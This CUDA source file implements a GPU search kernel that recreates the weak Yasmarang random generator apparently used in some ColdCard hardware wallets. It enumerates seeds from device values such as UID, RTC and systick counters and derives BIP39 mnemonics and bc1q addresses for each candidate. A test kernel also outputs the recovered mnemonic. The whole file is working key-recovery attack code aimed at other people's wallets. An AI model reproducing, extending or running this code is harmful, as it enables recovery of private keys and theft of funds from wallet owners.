// cc_search_kernel.cu — ColdCard search kernel
// Combines Yasmarang entropy generation with verified BIP39/BIP32 pipeline

#include "cc_search_kernel.cuh"
#include "include/addresses.h"
#include "include/bip39_mnemonic.h"
#include "include/bip39_wordlist.h"
#include "include/pbkdf2_hmac_sha512.h"
#include "include/cuda_compat.h"
#include "yasmarang.cuh"
#include <cstring>

__global__ void coldcard_search_kernel(
    uint32_t uid_low32,
    uint32_t rtc_tr,
    const uint32_t* __restrict__ ssr,
    const uint32_t* __restrict__ systick,
    const uint32_t* __restrict__ skip,
    char* __restrict__ out_addresses,
    int num_candidates)
{
    int idx = blockIdx.x * blockDim.x + threadIdx.x;
    if (idx >= num_candidates) return;

    uint32_t ssr_val = ssr[idx];
    uint32_t systick_val = systick[idx];
    uint32_t skip_val = skip[idx];

    // ----- Step 1: Generate entropy using Yasmarang -----
    uint32_t pad = uid_low32 ^ systick_val;
    uint32_t n = rtc_tr;
    uint32_t d = ssr_val;
    uint8_t dat = 0;

    uint32_t ng_pad = 0x0a8ce26f;
    uint32_t ng_n = 69;
    uint32_t ng_d = 233;
    uint8_t ng_dat = 0;

    // Advance by skip
    for (uint32_t i = 0; i < skip_val; ++i) {
        pad = (pad + dat + d * n);
        pad = (pad << 3) | (pad >> 29);
        n = pad | 2;
        d ^= (pad << 31) | (pad >> 1);
        dat ^= (uint8_t)((pad & 0xFF) ^ ((d >> 8) & 0xFF) ^ 1);
        
        ng_pad = (ng_pad + ng_dat + ng_d * ng_n);
        ng_pad = (ng_pad << 3) | (ng_pad >> 29);
        ng_n = ng_pad | 2;
        ng_d ^= (ng_pad << 31) | (ng_pad >> 1);
        ng_dat ^= (uint8_t)((ng_pad & 0xFF) ^ ((ng_d >> 8) & 0xFF) ^ 1);
    }

    // Generate 32 bytes of entropy
    uint8_t entropy[32];
    uint32_t last = 0;
    for (int pos = 0; pos < 32; ) {
        uint32_t chip;
        pad = (pad + dat + d * n);
        pad = (pad << 3) | (pad >> 29);
        n = pad | 2;
        d ^= (pad << 31) | (pad >> 1);
        dat ^= (uint8_t)((pad & 0xFF) ^ ((d >> 8) & 0xFF) ^ 1);
        chip = pad ^ (d << 5) ^ (pad >> 18) ^ (dat << 1);

        if (chip == last) chip ^= 0xA5A5A5A5;
        last = chip;

        uint32_t ng_chip;
        ng_pad = (ng_pad + ng_dat + ng_d * ng_n);
        ng_pad = (ng_pad << 3) | (ng_pad >> 29);
        ng_n = ng_pad | 2;
        ng_d ^= (ng_pad << 31) | (ng_pad >> 1);
        ng_dat ^= (uint8_t)((ng_pad & 0xFF) ^ ((ng_d >> 8) & 0xFF) ^ 1);
        ng_chip = ng_pad ^ (ng_d << 5) ^ (ng_pad >> 18) ^ (ng_dat << 1);
        
        chip ^= ng_chip;

        int take = (32 - pos) < 4 ? (32 - pos) : 4;
        for (int b = 0; b < take; ++b) {
            entropy[pos++] = (chip >> (8 * b)) & 0xFF;
        }
    }

    // ----- Step 2: BIP39 Mnemonic -----
    char mnemonic[256];
    bip39_entropy_to_mnemonic(entropy, mnemonic);

    // ----- Step 3: PBKDF2 Seed -----
    uint8_t seed64[64];
    int mnemonic_len = 0;
    while (mnemonic[mnemonic_len] != '\0') mnemonic_len++;
    pbkdf2_hmac_sha512_2048(
        (const uint8_t*)mnemonic,
        mnemonic_len,
        (const uint8_t*)"mnemonic",
        8,
        seed64
    );

    // ----- Step 4: Generate addresses -----
    WalletAddresses wallet;
    generate_wallet_addresses(seed64, 64, &wallet);

    // ----- Step 5: Output bc1q address (SegWit) -----
    char* addr = out_addresses + idx * 43;
    int i = 0;
    while (wallet.segwit[i] != '\0' && i < 42) {
        addr[i] = wallet.segwit[i];
        i++;
    }
    addr[i] = '\0';
}

// ----- Test Kernel: Single address with mnemonic -----
__global__ void test_single_address_gpu(
    uint32_t uid_low32,
    uint32_t rtc_tr,
    uint32_t ssr_val,
    uint32_t systick_val,
    uint32_t skip_val,
    char* __restrict__ out_address,
    char* __restrict__ out_mnemonic)
{
    // Generate entropy using Yasmarang
    uint32_t pad = uid_low32 ^ systick_val;
    uint32_t n = rtc_tr;
    uint32_t d = ssr_val;
    uint8_t dat = 0;

    uint32_t ng_pad = 0x0a8ce26f;
    uint32_t ng_n = 69;
    uint32_t ng_d = 233;
    uint8_t ng_dat = 0;

    for (uint32_t i = 0; i < skip_val; ++i) {
        pad = (pad + dat + d * n);
        pad = (pad << 3) | (pad >> 29);
        n = pad | 2;
        d ^= (pad << 31) | (pad >> 1);
        dat ^= (uint8_t)((pad & 0xFF) ^ ((d >> 8) & 0xFF) ^ 1);
        
        ng_pad = (ng_pad + ng_dat + ng_d * ng_n);
        ng_pad = (ng_pad << 3) | (ng_pad >> 29);
        ng_n = ng_pad | 2;
        ng_d ^= (ng_pad << 31) | (ng_pad >> 1);
        ng_dat ^= (uint8_t)((ng_pad & 0xFF) ^ ((ng_d >> 8) & 0xFF) ^ 1);
    }

    uint8_t entropy[32];
    uint32_t last = 0;
    for (int pos = 0; pos < 32; ) {
        uint32_t chip;
        pad = (pad + dat + d * n);
        pad = (pad << 3) | (pad >> 29);
        n = pad | 2;
        d ^= (pad << 31) | (pad >> 1);
        dat ^= (uint8_t)((pad & 0xFF) ^ ((d >> 8) & 0xFF) ^ 1);
        chip = pad ^ (d << 5) ^ (pad >> 18) ^ (dat << 1);

        if (chip == last) chip ^= 0xA5A5A5A5;
        last = chip;

        uint32_t ng_chip;
        ng_pad = (ng_pad + ng_dat + ng_d * ng_n);
        ng_pad = (ng_pad << 3) | (ng_pad >> 29);
        ng_n = ng_pad | 2;
        ng_d ^= (ng_pad << 31) | (ng_pad >> 1);
        ng_dat ^= (uint8_t)((ng_pad & 0xFF) ^ ((ng_d >> 8) & 0xFF) ^ 1);
        ng_chip = ng_pad ^ (ng_d << 5) ^ (ng_pad >> 18) ^ (ng_dat << 1);
        
        chip ^= ng_chip;

        int take = (32 - pos) < 4 ? (32 - pos) : 4;
        for (int b = 0; b < take; ++b) {
            entropy[pos++] = (chip >> (8 * b)) & 0xFF;
        }
    }

    // BIP39 Mnemonic
    char mnemonic[256];
    bip39_entropy_to_mnemonic(entropy, mnemonic);

    // Copy mnemonic to output
    int mnemonic_len = 0;
    while (mnemonic[mnemonic_len] != '\0' && mnemonic_len < 255) {
        out_mnemonic[mnemonic_len] = mnemonic[mnemonic_len];
        mnemonic_len++;
    }
    out_mnemonic[mnemonic_len] = '\0';

    // PBKDF2 Seed
    uint8_t seed64[64];
    pbkdf2_hmac_sha512_2048(
        (const uint8_t*)mnemonic,
        mnemonic_len,
        (const uint8_t*)"mnemonic",
        8,
        seed64
    );

    // Generate addresses
    WalletAddresses wallet;
    generate_wallet_addresses(seed64, 64, &wallet);

    // Output bc1q address
    int i = 0;
    while (wallet.segwit[i] != '\0' && i < 42) {
        out_address[i] = wallet.segwit[i];
        i++;
    }
    out_address[i] = '\0';
}